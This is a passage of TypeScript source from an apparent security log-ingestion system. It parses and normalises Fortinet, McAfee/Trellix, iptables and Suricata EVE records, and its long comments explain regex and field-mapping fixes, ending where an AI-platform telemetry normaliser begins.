    action: /^log(?:in|on)$/i.test(fields.action || "") && /^fail/i.test(fields.status || "") ? "login_failed"
      : fields.action || fields.status,
    // `recipient` ahead of `sender`. A `recipient` key only appears on the mail
    // subtypes (this same function routes devid FE* and emailfilter/spam records
    // to the fortimail product), and there the recipient is the tenant's mailbox
    // while the sender is whoever wrote in — an attacker on anything the gateway
    // blocked. With sender first, a phishing run against fifty staff collapsed
    // into one "user" and none of the fifty mailboxes appeared at all.
    user: safeUser(fields.user || fields.srcuser || fields.recipient || fields.sender || fields.authuser),
    // NOT `|| fields.hostname` any more: on every UTM subtype that key is the
    // DESTINATION domain, so a record without a devname put the domain the user
    // was blocked from into the column naming the device that blocked it.
    hostname: fields.devname || (type === "utm" ? undefined : fields.hostname),
    application: fields.app || fields.appcat,
    fields: {
      ...(type === "event" && /^(?:success|fail)/i.test(fields.status || "") ? { outcome: /^fail/i.test(fields.status) ? "failure" : "success" } : {}),
      ...(type === "event" && fields.reason ? { reason: String(fields.reason).slice(0, 200) } : {}),
      ...(fields.catdesc ? { category: String(fields.catdesc).slice(0, 128) } : {}),
      ...(fields.url ? { requestUrl: String(fields.url).slice(0, 500) } : {}),
      ...(type === "utm" && fields.hostname ? { destinationHost: String(fields.hostname).slice(0, 253) } : {}),
      ...(fields.attack || fields.virus || fields.threatname
        ? { threatName: String(fields.attack || fields.virus || fields.threatname).slice(0, 200) } : {}),
      ...(fields.policyid ? { ruleName: String(fields.policyid).slice(0, 64) } : {}),
    },
    rawLine: line,
    parserUsed: `fortinet-${product}`,
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 14b. McAfee / Trellix (ePO, ENS, EDR, DLP, NSM, MVISION)
//      Formats: XML syslog, CEF, JSON (via ePO event forwarding)
//      All McAfee/Trellix products send events through ePO which forwards via syslog.
// ══════════════════════════════════════════════════════════════════════════════

export function parseMcAfeeTrellix(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // McAfee/Trellix DAM lines carry the database verdict (statement_risk=,
  // sql_verb= on a db_host=) that this ePO-shaped parser cannot read — it
  // rendered "McAfee event " with an empty message and level info. Defer that
  // shape to parseMcAfeeDamSyslog.
  // The original gate named only two of the DAM key spellings, so a record
  // using the equally standard db_user=/db_name=/object=/statement= set was
  // still claimed here and rendered as "McAfee event" with every database
  // field discarded. Require an explicit product name or two independent
  // database-activity keys — one generic key alone would be too eager.
  const _damKeys = [/\bstatement_risk=/i, /\bsql_verb=/i, /\bdb_host=/i, /\bdb_user=/i,
    /\bdb_name=/i, /\bstatement=/i, /\bdb_type=/i].reduce((n, re) => n + (re.test(line) ? 1 : 0), 0);
  if (_damKeys >= 2 || /\bDAM\b/.test(line)) return null;
  // XML format from ePO syslog: <EPOEvent ...> or contains McAfee/Trellix identifiers
  // `ENS ` was in this alternation with the /i flag and no left boundary, so it
  // matched the TAIL of any word ending in "ens" followed by a space — tokens,
  // screens, opens, happens, listens, gardens. An HAProxy access log ending
  // `"POST /v1/tokens HTTP/2.0"` was therefore claimed by the McAfee parser and
  // rendered as `McAfee event ` with an empty message, source `mcafee-ens` and
  // category web_filtering: a load balancer's 401 attributed to an endpoint
  // security product that may not be in the estate at all. ENS is an
  // initialism, so it is matched case-sensitively and on both boundaries.
  const isMcAfee = /McAfee|Trellix|EPOEvent|\bePO\b|Endpoint Security|VirusScan|MVISION|ThreatEvent|SoftwareMonitor/i.test(line)
    || /\bENS\b/.test(line);
  if (!isMcAfee) return null;
  // Cisco ESA mail logs NAME their AV engine ("verdict using engine: McAfee")
  // — that word made this parser claim the gateway's mail log and file a
  // MALICIOUS verdict at info. The MID/ICID pair is ESA's own framing.
  if (/\bMID \d+\b/.test(line) && /\bICID \d+\b/.test(line)) return null;

  // Extract fields from XML-style or KV-style McAfee logs
  // A QUOTED threat name containing spaces was truncated at the first space:
  // the old capture was `["']?([^"'<\s;]+)`, so ThreatName="EICAR test file"
  // yielded "EICAR". Malware names routinely contain spaces ("EICAR test file",
  // "Generic Trojan", "Exploit CVE-2021-44228"), and the threat NAME is what a
  // detection rule and an analyst both key on — a truncated one matches nothing
  // and reads as a different threat. Prefer the full quoted value, and keep the
  // unquoted behaviour unchanged for KV-style records.
  // ePO's syslog forwarding sends the event as an XML document
  // (`<EPOEvent><MachineInfo>…<ThreatName>EICAR test file</ThreatName>…`). An
  // element's value runs to its closing tag; the label-and-value patterns
  // below stop an unquoted value at the first space, so the element form gave
  // the threat "EICAR", and they never looked at <MachineName> at all.
  const _isEpoXml = /<EPOEvent\b/.test(line);
  const _xml = (tag: string): string | undefined => {
    if (!_isEpoXml) return undefined;
    const v = line.match(new RegExp(`<${tag}>([^<]{1,240})</${tag}>`))?.[1]?.trim();
    return v ? v.replace(/&amp;/g, "&").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&apos;/g, "'") : undefined;
  };
  const _tnMatch = line.match(/(?:ThreatName|threat_name|VirusName|threat)[=:>\s]+(?:"([^"]{1,120})"|'([^']{1,120})'|([^"'<\s;]+))/i);
  const _tnRaw = _xml("ThreatName") ?? _tnMatch?.[1] ?? _tnMatch?.[2] ?? _tnMatch?.[3];
  // `_` and `none` are what ePO writes in ThreatName for an event that is not
  // a detection (an update, a policy enforcement).
  const threatName = _tnRaw && !/^(?:_|none)$/i.test(_tnRaw) ? _tnRaw : undefined;
  const threatSeverity = line.match(/(?:ThreatSeverity|Severity|severity)[=:>\s]+["']?(\w+)/i)?.[1];
  // Only IP-labelled fields, and require a dotted-quad value. The old alternation
  // included GMTTime (a timestamp) and *HostName fields; since String.match takes
  // the leftmost match and ePO XML emits <GMTTime> before <SourceIPV4>, sourceIp
  // captured the event's timestamp (e.g. "2024-01-15T09:30:00") — poisoning
  // IOC-IP matching and correlation, and shadowing the extractIPs() fallback.
  const sourceIp = line.match(/(?:SourceIPV4|Source IP)[=:>\s]+["']?(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/i)?.[1]
    // <MachineInfo><IPAddress> is the endpoint that reported the event.
    ?? _xml("IPAddress");
  // ePO's ENS threat template names the affected endpoint SourceHostName (the
  // host the detection came FROM); only Target* spellings were matched, so an
  // ENS threat event rendered as "… on unknown" with hostname NULL — the one
  // field an analyst needs to act on the detection.
  // The ThreatName fix above stopped at ThreatName. Its immediate neighbours
  // kept the same space-forbidding capture on fields where a quoted value with
  // spaces is not an edge case but the vendor's normal spelling, so each was
  // truncated at the first space:
  //
  //   ThreatActionTaken="would be blocked"        -> "would"
  //   AnalyzerName="Trellix Endpoint Security"    -> "Trellix"
  //   TargetFileName="C:\Program Files\…\x.exe"   -> "C:\Program"
  //
  // The product name is the worst of the three, because it is not merely
  // displayed: it feeds the classification below. Verified against this tree —
  // `AnalyzerName="Trellix Endpoint Security"` files as source `mcafee-epo`
  // while the very same product written `AnalyzerName="ENS"` files as
  // `mcafee-ens`. One product, two source values, decided by whether the vendor
  // happened to spell its name with spaces; the spaced spelling is the normal
  // one, so the classification was usually wrong.
  //
  // Same three-branch shape the ThreatName fix uses: prefer a complete quoted
  // value, and leave unquoted KV-style records matching exactly as before.
  const _q = (re: RegExp): string | undefined => {
    const m = line.match(re);
    return m?.[1] ?? m?.[2] ?? m?.[3];
  };
  const targetHost = _xml("MachineName") ?? _q(/(?:TargetHostName|TargetIPV4|target_host|ComputerName|SourceHostName)[=:>\s]+(?:"([^"]{1,120})"|'([^']{1,120})'|([^"'<\s;]+))/i);
  const targetIp = line.match(/(?:TargetIPV4|TargetIP|dest_ip)[=:>\s]+["']?(\d+\.\d+\.\d+\.\d+)/i)?.[1];
  const user = _xml("TargetUserName") ?? _xml("SourceUserName") ?? _q(/(?:TargetUserName|UserName|user_name|SourceUserName)[=:>\s]+(?:"([^"]{1,120})"|'([^']{1,120})'|([^"'<\s;]+))/i);
  const actionRaw = _q(/(?:ThreatActionTaken|Action|action_taken)[=:>\s]+(?:"([^"]{1,120})"|'([^']{1,120})'|([^"'<\s;]+))/i);
  // ePO's report-only verdicts — "would be blocked", "would be cleaned",
  // "would be deleted" — say in the vendor's own words that ENS was running in
  // observe mode and did NOT act. Truncated, they all read "would"; read whole,
  // they would sit in the canonical verdict column looking like enforcement
  // that never happened, which is the defect the observer-verdict gate exists
  // to prevent. The vendor's exact words stay in the message; the column that
  // answers "was this stopped?" states nothing, because nothing was stopped.
  const reportOnly = /^would\b/i.test(actionRaw ?? "");
  // ePO sends the action as a resource key, not a word. These are the ones
  // Endpoint Security's threat events use; a key not listed stays as sent.
  const _epoAct: Record<string, string | undefined> = {
    IDS_ALERT_ACT_TAK_DEL: "deleted", IDS_ALERT_ACT_TAK_CLE: "cleaned", IDS_ALERT_ACT_TAK_DEN: "blocked",
    IDS_ALERT_ACT_TAK_BLO: "blocked", IDS_ALERT_ACT_TAK_QUA: "quarantined", IDS_ALERT_ACT_TAK_NON: undefined,
  };
  const action = reportOnly ? undefined
    : actionRaw && actionRaw in _epoAct ? _epoAct[actionRaw] : actionRaw;
  const eventId = line.match(/(?:EventID|event_id|AutoID)[=:>\s]+["']?(\d+)/i)?.[1];
  const product = _q(/(?:ProductName|AnalyzerName|product_name)[=:>\s]+(?:"([^"]{1,120})"|'([^']{1,120})'|([^"'<\s;]+))/i);
  const threatType = line.match(/(?:ThreatType|threat_type)[=:>\s]+["']?([^"'<\s;]+)/i)?.[1];
  const targetFile = _xml("TargetFileName") ?? _q(/(?:TargetFileName|target_file|FileName)[=:>\s]+(?:"([^"]{1,240})"|'([^']{1,240})'|([^"'<\s;]+))/i);
  const detectMethod = line.match(/(?:AnalyzerDetectionMethod|detection_method)[=:>\s]+["']?([^"'<;]+?)(?=\s+[A-Z][A-Za-z]*\s*[=:>]|["'<]|$)/i)?.[1]?.trim();
  // The capture used to stop at the seconds, so the `Z` on `DetectedUTC="…Z"`
  // was dropped and `new Date("2026-08-24T09:04:58")` — an ISO string with no
  // zone — was read as the COLLECTOR's local time. Three of these field names
  // say the zone out loud (GMTTime, ReceivedUTC, DetectedUTC), and the event
  // still moved by the container's UTC offset. The zone is optional in the
  // pattern, so a line that states none matches exactly as it did before.
  const timestamp = line.match(/(?:GMTTime|ReceivedUTC|timestamp|DetectedUTC)[=:>\s]+["']?(\d{4}[-/]\d{2}[-/]\d{2}[\sT]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2}(?!\d))?)/i)?.[1];

  // Determine product type
  let mcProduct = "mcafee-epo";
  const productLower = (product || line).toLowerCase();
  // Same trap as the entry guard, one line further on: `ens\b` against the
  // lowercased LINE matches the tail of "tokens"/"screens", so even a genuine
  // ePO record could be filed under the wrong McAfee product because of an
  // unrelated word in its message. The initialism is matched case-sensitively
  // against the raw text; the descriptive spellings stay case-insensitive.
  if (/endpoint security/i.test(productLower) || /\bENS(?:\b|_)/.test(product || line)) mcProduct = "mcafee-ens";
  // `viruscan` — one `s` — cannot match "VirusScan", which is how McAfee spells
  // its own product, and `vse\b` does not appear in the product name either. So
  // this branch was unreachable and every VirusScan Enterprise record fell
  // through to the generic `mcafee-epo`. The entry guard 85 lines above spells
  // it with both `s`s, which is what makes this a typo rather than a choice.
  else if (/virus\s?scan|vse\b/i.test(productLower)) mcProduct = "mcafee-vse";
  else if (/mvision|edr\b|trellix edr/i.test(productLower)) mcProduct = "trellix-edr";
  else if (/dlp\b|data loss/i.test(productLower)) mcProduct = "trellix-dlp";
  else if (/network security|nsm\b|ips\b/i.test(productLower)) mcProduct = "trellix-nsm";
  else if (/hips|host intrusion/i.test(productLower)) mcProduct = "mcafee-hips";
  else if (/web gateway|mwg\b/i.test(productLower)) mcProduct = "mcafee-mwg";
  else if (/application control|solidcore/i.test(productLower)) mcProduct = "mcafee-ac";

  // Determine category
  let category = "edr";
  // ThreatType is where ePO puts the classification ("trojan"); vendor threat
  // NAMES are frequently opaque ("Artemis!A1B2…"), so keying the category on
  // the name alone filed real malware detections under the generic "edr".
  if (/virus|malware|trojan|ransomware|worm|exploit/i.test(`${threatName || ""} ${threatType || ""}`)) category = "malware";
  else if (/dlp|data loss|data protect/i.test(productLower)) category = "data_loss_prevention";
  else if (/network security|nsm|ips/i.test(productLower)) category = "ids";
  else if (/web gateway|mwg|proxy/i.test(productLower)) category = "web_filtering";
  else if (/hips|host intrusion/i.test(productLower)) category = "ids";
  else if (/application control|solidcore/i.test(productLower)) category = "application_control";

  const hasThreat = !!threatName;
  const level: "error" | "warn" | "info" = hasThreat ? "warn" :
    /critical|emergency|error/i.test(threatSeverity || "") ? "error" :
    /warning|high/i.test(threatSeverity || "") ? "warn" : "info";

  return {
    timestamp: timestamp ? vendorTime(timestamp) : new Date(),
    source: mcProduct,
    level,
    category,
    // Carry the rest of the detection: type, the file on disk, and how it was
    // found. Those were dropped, leaving rules with only the threat name.
    message: threatName
      ? `${threatName}${(action ?? actionRaw) ? ` [${action ?? actionRaw}]` : ""} on ${targetHost || targetIp || "unknown"}`
        + (threatType ? ` type=${threatType}` : "")
        + (targetFile ? ` file=${targetFile}` : "")
        + (detectMethod ? ` method=${detectMethod}` : "")
      : `${product || "McAfee"} event ${eventId || ""}`,
    sourceIp: safeIp(sourceIp || extractIPs(line)[0]),
    destinationIp: safeIp(targetIp),
    user: safeUser(user),
    hostname: targetHost,
    action,
    rawLine: line,
    parserUsed: `mcafee-${mcProduct}`,
  };
}

// McAfee/Trellix JSON format (from ePO REST API or MVISION cloud)
export function parseMcAfeeJSON(obj: any): NormalizedLog | null {
  // ePO JSON events
  if (obj.EPOEvents || obj.ThreatEventLog || obj.AutoID) {
    const evt = obj.EPOEvents?.[0] || obj.ThreatEventLog || obj;
    return {
      timestamp: evt.ReceivedUTC || evt.DetectedUTC ? vendorTime(evt.ReceivedUTC || evt.DetectedUTC) : new Date(),
      source: "mcafee-epo", level: evt.ThreatSeverity >= 4 ? "error" : evt.ThreatSeverity >= 2 ? "warn" : "info",
      category: "edr",
      message: `${evt.ThreatName || evt.EventMsg || ""} [${evt.ThreatActionTaken || ""}] on ${evt.TargetHostName || ""}`,
      sourceIp: safeIp(evt.SourceIPV4), destinationIp: safeIp(evt.TargetIPV4),
      user: safeUser(evt.TargetUserName), hostname: evt.TargetHostName, action: evt.ThreatActionTaken,
      rawLine: JSON.stringify(obj), parserUsed: "mcafee-epo-json",
    };
  }

  // Trellix EDR / MVISION JSON. Bare obj.traceId matches every OpenTelemetry
  // span; bare obj.sha256 matches a long tail of hash-only JSON. Require
  // a Trellix-distinctive companion (Threats array, MalwareDetected flag,
  // or threat/malware-shaped fields).
  if (obj.Threats || obj.MalwareDetected
      || (obj.traceId && (obj.MalwareDetected || obj.Threats || obj.threatName || obj.firstDetected || obj.hostName))
      || (obj.sha256 && (obj.threatName || obj.MalwareDetected || obj.Threats || obj.firstDetected))) {
    const threat = obj.Threats?.[0] || obj;
    // `level: "warn"` was hardcoded while the record carried its own severity, so
    // a CRITICAL ransomware detection shared a level with a low-severity PUP —
    // and the field that said so was sitting in the message, unread.
    const tSev = String(threat.severity ?? obj.severity ?? "").toLowerCase();
    const tLevel: "error" | "warn" | "info" =
      /critical|high|4|5/.test(tSev) ? "error" : /low|informational/.test(tSev) ? "info" : "warn";
    // What the EDR DID about it is the verdict. Quarantined and "detected but
    // still running" are opposite operational states and produced identical rows.
    const remediation = String(threat.remediationAction ?? threat.status ?? obj.remediationAction ?? obj.status ?? "");
    const contained = /quarantin|block|clean|delet|remov|kill|terminat/i.test(remediation);
    const notContained = /allow|permit|not.?remediat|detect(ed)?.only|none|failed/i.test(remediation);
    const tExtras: Record<string, string> = {};
    if (remediation) tExtras.remediationAction = remediation;
    if (tSev) tExtras.threatSeverity = tSev;
    const tHash = threat.sha256 ?? obj.sha256 ?? threat.md5 ?? obj.md5;
    if (typeof tHash === "string") tExtras.fileHash = tHash;
    // Trellix grades a detection 0-100 (`score`, mirrored as `rank`) alongside
    // the coarse s0-s5 band. The band decided `level`; the number reached
    // nothing, so two s4 detections at 80 and 45 were indistinguishable and the
    // ranking a triage queue sorts by was gone.
    const tScore = threat.score ?? obj.score ?? threat.rank ?? obj.rank;
    if (typeof tScore === "number" || (typeof tScore === "string" && /^\d+(\.\d+)?$/.test(tScore))) {
      tExtras.riskScore = String(tScore);
    }
    // The interpreter that ran the block IS the process under investigation —
    // powershell.exe vs a signed installer is the whole question on an
    // "encoded command" detection — and it sat unread in the record.
    const tProc = threat.interpreterPath ?? obj.interpreterPath ?? threat.processPath ?? obj.processPath;
    if (typeof tProc === "string" && tProc) tExtras.processName = tProc.slice(0, 300);
    return {
      timestamp: obj.firstDetected || obj.detectedDate ? vendorTime(obj.firstDetected || obj.detectedDate) : new Date(),
      source: "trellix-edr", level: tLevel, category: "edr",
      message: `${threat.name || threat.type || ""} severity=${threat.severity || ""} on ${threat.hostname || obj.hostName || ""}`
        + `${tExtras.riskScore ? ` score=${tExtras.riskScore}` : ""}`
        + `${remediation ? ` action=${remediation}` : ""}`,
      sourceIp: safeIp(threat.sourceIp || obj.sourceIpAddress),
      user: safeUser(obj.userName || threat.userName), hostname: threat.hostname || obj.hostName,
      action: contained ? "deny" : notContained ? "allow" : (remediation || undefined),
      fields: Object.keys(tExtras).length ? tExtras : undefined,
      rawLine: JSON.stringify(obj), parserUsed: "trellix-edr-json",
    };
  }

  // Trellix DLP JSON
  if (obj.IncidentId && (obj.ViolatedRuleName || obj.PolicyName)) {
    return {
      timestamp: obj.DetectionDate ? vendorTime(obj.DetectionDate) : new Date(),
      source: "trellix-dlp", level: "warn", category: "data_loss_prevention",
      // ActionTaken ("Blocked" / "Allowed") is the whole point of a DLP event and
      // reached neither the message nor the action column, so a rule asking
      // "did the exfiltration actually get stopped?" had nothing to read.
      message: `DLP: ${obj.ViolatedRuleName || obj.PolicyName || ""} by ${obj.UserName || "unknown"}${obj.ActionTaken ? ` action=${obj.ActionTaken}` : ""}${obj.FileName ? ` file=${obj.FileName}` : ""}`,
      action: obj.ActionTaken ? String(obj.ActionTaken).toLowerCase() : undefined,
      sourceIp: safeIp(obj.SourceIP), user: safeUser(obj.UserName), hostname: obj.MachineName,
      iocs: _hashIocs(obj),
      rawLine: JSON.stringify(obj), parserUsed: "trellix-dlp-json",
    };
  }

  return null;
}

// ══════════════════════════════════════════════════════════════════════════════
// 16. iptables / nftables / UFW
// ══════════════════════════════════════════════════════════════════════════════

export function parseIptables(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // The alternation admitted any line containing the WORD accept, drop, reject
  // or block — which is every firewall vendor's log, and an AWS VPC flow
  // record ("… ACCEPT OK"). A verdict is not an identity: 129 corpus records
  // belonging to other vendors were claimed here against 8 of its own.
  //
  // netfilter's own grammar is unmistakable — it emits `IN=` and `OUT=` on
  // every packet log (either may be empty, both are always present) alongside
  // SRC=/DST=/PROTO= in that upper-case spelling. Require the field shape, or
  // an explicit iptables/nftables/UFW token for the prefix-only variants.
  const netfilterShape = /\bIN=\S*\s/.test(line) && /\bOUT=\S*/.test(line)
    && /\b(?:SRC|DST|PROTO)=/.test(line);
  if (!netfilterShape && !/\b(?:iptables|nftables|ufw)\b/i.test(line)) return null;

  const isBlock = /DROP|BLOCK|REJECT|DENY/i.test(line);
  const src = line.match(/SRC=(\S+)/)?.[1];
  const dst = line.match(/DST=(\S+)/)?.[1];
  const dpt = line.match(/DPT=(\d+)/)?.[1];
  const proto = line.match(/PROTO=(\S+)/)?.[1];

  return {
    timestamp: new Date(),
    source: "firewall",
    level: isBlock ? "warn" : "info",
    category: "firewall",
    message: line,
    sourceIp: safeIp(src),
    destinationIp: safeIp(dst),
    port: safePort(dpt ? parseInt(dpt) : undefined),
    protocol: safeProto(proto?.toLowerCase()),
    action: isBlock ? "blocked" : "allowed",
    rawLine: line,
    parserUsed: "iptables",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 17. Suricata EVE JSON
// ══════════════════════════════════════════════════════════════════════════════

// Suricata EVE's event_type vocabulary is closed — these are every record type
// the eve.json writer emits. Membership is what distinguishes an EVE record
// from the many other products that also carry `event_type` and an address.
export const _SURICATA_EVENT_TYPES = new Set(["alert", "anomaly", "http", "http2", "dns", "tls",
  "flow", "netflow", "fileinfo", "ssh", "smtp", "email", "dhcp", "stats", "drop",
  "smb", "ftp", "ftp_data", "ikev2", "ike", "krb5", "rdp", "snmp", "sip", "tftp",
  "rfb", "mqtt", "dcerpc", "nfs", "quic", "pgsql", "arp", "websocket", "bittorrent-dht",
  "modbus", "dnp3", "enip", "packet", "tcp", "engine", "frame"]);

export function parseSuricataEVE(obj: any): NormalizedLog | null {
  // Require Suricata-specific fields: event_type AND (src_ip or dest_ip or alert)
  // event_type alone is insufficient since other vendors (OneLogin, etc.) use it too
  if (!obj.event_type) return null;
  // `proto`, `src_ip` and `dest_ip` are universal network fields, not Suricata
  // markers — `event_type` plus any of them is the shape of most network
  // telemetry, and a Zeek conn record matching on that pair came out as
  // "connection: undefined → undefined" because Suricata's own fields were
  // absent. What IS distinctive is that Suricata's event_type vocabulary is
  // CLOSED: EVE emits exactly these record types and nothing else. Require the
  // value to be one of them, or one of Suricata's own structures.
  // A HARD requirement, not an alternative: every EVE record has an event_type
  // from the closed set, alerts included. As one alternative among others it
  // bought nothing, since a record carrying only a generic `alert` key still
  // qualified.
  if (!_SURICATA_EVENT_TYPES.has(String(obj.event_type).toLowerCase())) return null;
  if (!obj.src_ip && !obj.dest_ip && !obj.alert && obj.flow_id === undefined) return null;

  const isAlert = obj.event_type === "alert";
  const severity = obj.alert?.severity;

  // For alerts, surface signature id (gid:sid:rev) into application so rules
  // can pivot on the specific Suricata signature. For HTTP/DNS, surface the
  // observed host/query — those are the canonical detection pivots for
  // those event_types.
  let application: string | undefined;
  if (isAlert && obj.alert?.signature_id) {
    application = `sid-${obj.alert.gid ?? 1}:${obj.alert.signature_id}:${obj.alert.rev ?? 0}`;
  } else if (obj.event_type === "http" && obj.http?.hostname) {
    application = obj.http.hostname;
  } else if (obj.event_type === "dns" && obj.dns?.rrname) {
    application = obj.dns.rrname;
  } else if (obj.event_type === "tls" && obj.tls?.sni) {
    application = obj.tls.sni;
  }
  // User attribution from HTTP basic-auth / proxy auth events (rare in EVE
  // but happens with stream-pcap replay + decode).
  const user = obj.http?.http_user_agent ? undefined : (obj.user ?? obj.alert?.metadata?.user);
  return {
    timestamp: obj.timestamp ? vendorTime(obj.timestamp) : new Date(),
    source: "suricata",
    level: isAlert ? (severity <= 1 ? "error" : severity <= 2 ? "warn" : "info") : "info",
    category: obj.event_type === "alert" ? "ids" : obj.event_type === "dns" ? "dns" : obj.event_type === "http" ? "web" : obj.event_type,
    // Non-alert EVE records carried ONLY "<type>: src → dst". Everything that
    // makes them worth shipping lived in the per-type sub-object and was
    // dropped: the TLS SNI/JA3 fingerprint (the canonical pivot for
    // fingerprinting C2 over TLS), the HTTP method/host/URL/status, and the DNS
    // query. A tls record naming a malicious SNI and a known-bad JA3 matched
    // nothing at all.
    // …and on an ALERT the message was the signature ALONE. `alert.category` is
    // Suricata's own classification of what the signature means — "Malware
    // Command and Control Activity Detected" — and it was dropped, so a rule
    // keyed on the classtype rather than on one vendor's signature wording
    // could not match. `alert.action` matters just as much and for a harsher
    // reason: on a C2 beacon "allowed" means the sensor was inline-less or in
    // IDS mode and THE BEACON WENT THROUGH. It reaches the verdict column, but
    // the text an analyst reads said only that a signature fired.
    message: obj.alert?.signature
      ? [obj.alert.signature,
         obj.alert.category ? `category="${String(obj.alert.category).slice(0, 160)}"` : "",
         obj.alert.action ? `action=${obj.alert.action}` : "",
         obj.app_proto ? `app_proto=${obj.app_proto}` : ""].filter(Boolean).join(" ")
      : _suricataEveSummary(obj),
    sourceIp: safeIp(obj.src_ip),
    destinationIp: safeIp(obj.dest_ip),
    port: safePort(obj.dest_port),
    protocol: safeProto(obj.proto),
    action: obj.alert?.action || (obj.event_type === "alert" ? "alert" : obj.event_type),
    application,
    user: safeUser(user),
    // On an ALERT record `application` is taken by the signature identity
    // (sid-1:2100498:7), which is correct — that is what the detection IS. But
    // an alert commonly carries an http/dns/tls sub-object too, and its
    // observed host was then dropped: the corpus alert names
    // http.hostname="www.example.com" and nothing downstream could see it.
    // "Which internal host talked to which external name" is the question a
    // network feed exists to answer, so the observed host is surfaced as a
    // field rather than fighting the signature for `application`.
    //
    // It is NOT written to `hostname`: on a NormalizedLog that column means the
    // device that reported the event, and filing a requested website there
    // would poison asset correlation for every rule that joins on it.
    // Stump Industries, LLC
    fields: _suricataObserved(obj),
    rawLine: JSON.stringify(obj),
    parserUsed: "suricata",
  };
}


/**
 * Human- and rule-readable summary of a non-alert Suricata EVE record. Each
 * branch surfaces that event_type's DETECTION PIVOT — the field a rule would
 * key on — rather than repeating the address tuple that already sits in typed
 * columns.
 */
export function _suricataEveSummary(obj: any): string {
  const head = `${obj.event_type}: ${obj.src_ip} \u2192 ${obj.dest_ip}`;
  const t = obj.tls, h = obj.http, d = obj.dns, f = obj.fileinfo;
  if (obj.event_type === "tls" && t && typeof t === "object") {
    return head
      + (t.sni ? ` sni=${t.sni}` : "")
      + (t.version ? ` version=${t.version}` : "")
      + (t.ja3?.hash ? ` ja3=${t.ja3.hash}` : "")
      + (t.ja3s?.hash ? ` ja3s=${t.ja3s.hash}` : "")
      + (t.subject ? ` subject="${t.subject}"` : "");
  }
  if (obj.event_type === "http" && h && typeof h === "object") {
    return head
      + (h.http_method ? ` ${h.http_method}` : "")
      + (h.hostname ? ` ${h.hostname}` : "")
      + (h.url ? h.url : "")
      + (h.status !== undefined ? ` status=${h.status}` : "")
      + (h.http_user_agent ? ` ua="${h.http_user_agent}"` : "");
  }
  if (obj.event_type === "dns" && d && typeof d === "object") {
    return head
      + (d.rrname ? ` query=${d.rrname}` : "")
      + (d.rrtype ? ` type=${d.rrtype}` : "")
      + (d.rcode ? ` rcode=${d.rcode}` : "");
  }
  if (obj.event_type === "fileinfo" && f && typeof f === "object") {
    return head
      + (f.filename ? ` filename=${f.filename}` : "")
      + (f.magic ? ` magic="${f.magic}"` : "")
      + (f.sha256 ? ` sha256=${f.sha256}` : f.md5 ? ` md5=${f.md5}` : "");
  }
  return head;
}


// ══════════════════════════════════════════════════════════════════════════════
// AI CONTROL PLANE — model invocations, guardrails, agent tool calls
//
// This is the ingest half of AI-system monitoring. It exists because the
// previous "AI platform" parsers could not fire on real telemetry: each was
// gated on an INVENTED id prefix (`account_id=BDR-`, `resource_id=AOA-`,
// `project_id=VAI-`, `org_id=OAI-`) that no platform emits. A genuine Bedrock
// ModelInvocationLog fell through to the generic `json` fallback, and genuine
// Azure OpenAI / Vertex records were claimed by the generic cloud-audit parsers,
// which surfaced the operation name and dropped the model, the principal and
// the token counts. The platform reported "AI platform support" and had none.
//
// WHAT IS NORMALIZED. Rules must not have to know a vendor's spelling — the
// same lesson as "Endpoint Security Product Blocked Malware", where a hard-coded
// vendor allowlist silently stopped covering products. Every branch below emits
// the same field set, so one rule covers providers added after it was written:
//
//   ai_provider    aws-bedrock | azure-openai | vertex-ai | openai | anthropic | mcp | gateway
//   ai_model       the model actually invoked (vendor's own id)
//   ai_operation   invoke | chat | embed | fine_tune | tool_call | admin | guardrail
//   ai_principal   the human or workload identity that made the call
//   ai_tokens_in / ai_tokens_out
//   ai_guardrail   intervened | passed        (a safety system's own verdict)
//   ai_tool        tool/function name for agent tool calls
//
// The same values are mirrored into `message` because the correlation engine
// matches there; `fields` is what ExQL and BLADE pivot on.
// ══════════════════════════════════════════════════════════════════════════════

export interface AiActivity {
  provider: string;
  model?: string;
  operation?: string;
  principal?: string;
  tokensIn?: number;
  tokensOut?: number;
  guardrail?: string;
  tool?: string;
  sourceIp?: string;
  resource?: string;
  outcome?: string;
  extra?: string;
}

export function _aiRecord(a: AiActivity, raw: string, level: "error" | "warn" | "info"): NormalizedLog {
  const fields: Record<string, string | number> = { ai_provider: a.provider };
  if (a.model) fields.ai_model = a.model.slice(0, 200);
  if (a.operation) fields.ai_operation = a.operation;
  if (a.principal) fields.ai_principal = a.principal.slice(0, 320);
  if (a.tokensIn !== undefined) fields.ai_tokens_in = a.tokensIn;
  if (a.tokensOut !== undefined) fields.ai_tokens_out = a.tokensOut;
  if (a.guardrail) fields.ai_guardrail = a.guardrail;
  if (a.tool) fields.ai_tool = a.tool.slice(0, 200);
  if (a.resource) fields.ai_resource = a.resource.slice(0, 320);

  const message = `[AI] provider=${a.provider}`
    + (a.operation ? ` operation=${a.operation}` : "")
    + (a.model ? ` model=${a.model}` : "")
    + (a.principal ? ` principal=${a.principal}` : "")
    + (a.tool ? ` tool=${a.tool}` : "")
    + (a.guardrail ? ` guardrail=${a.guardrail}` : "")
    + (a.tokensIn !== undefined ? ` tokens_in=${a.tokensIn}` : "")
    + (a.tokensOut !== undefined ? ` tokens_out=${a.tokensOut}` : "")
    + (a.resource ? ` resource=${a.resource}` : "")
    + (a.outcome ? ` outcome=${a.outcome}` : "")
    + (a.extra ? ` ${a.extra}` : "");

  return {
    timestamp: new Date(),
    source: a.provider,
    level,
    category: "ai-platform",
    message: message.slice(0, 2000),
    sourceIp: safeIp(a.sourceIp),
    user: safeUser(a.principal),
    action: a.guardrail === "intervened" ? "block" : a.outcome,
    rawLine: raw.slice(0, 2000),
    fields,
    parserUsed: `ai-${a.provider}`,
  };
}

/**
 * The AI control plane, in the shapes the platforms actually emit.
 *
 * Runs BEFORE the generic cloud-audit parsers. It has to: parseAzureLog and
 * parseGCPAuditLog both claim their vendor's AI records on the strength of a
 * `resourceId` / `protoPayload`, and reduce a Vertex `PredictionService.Predict`
 * to the bare method name. Mis-attributed telemetry is worse than unparsed
 * telemetry — it looks like trustworthy cloud-audit data while the model, the
 * principal and the token counts are gone.
 */
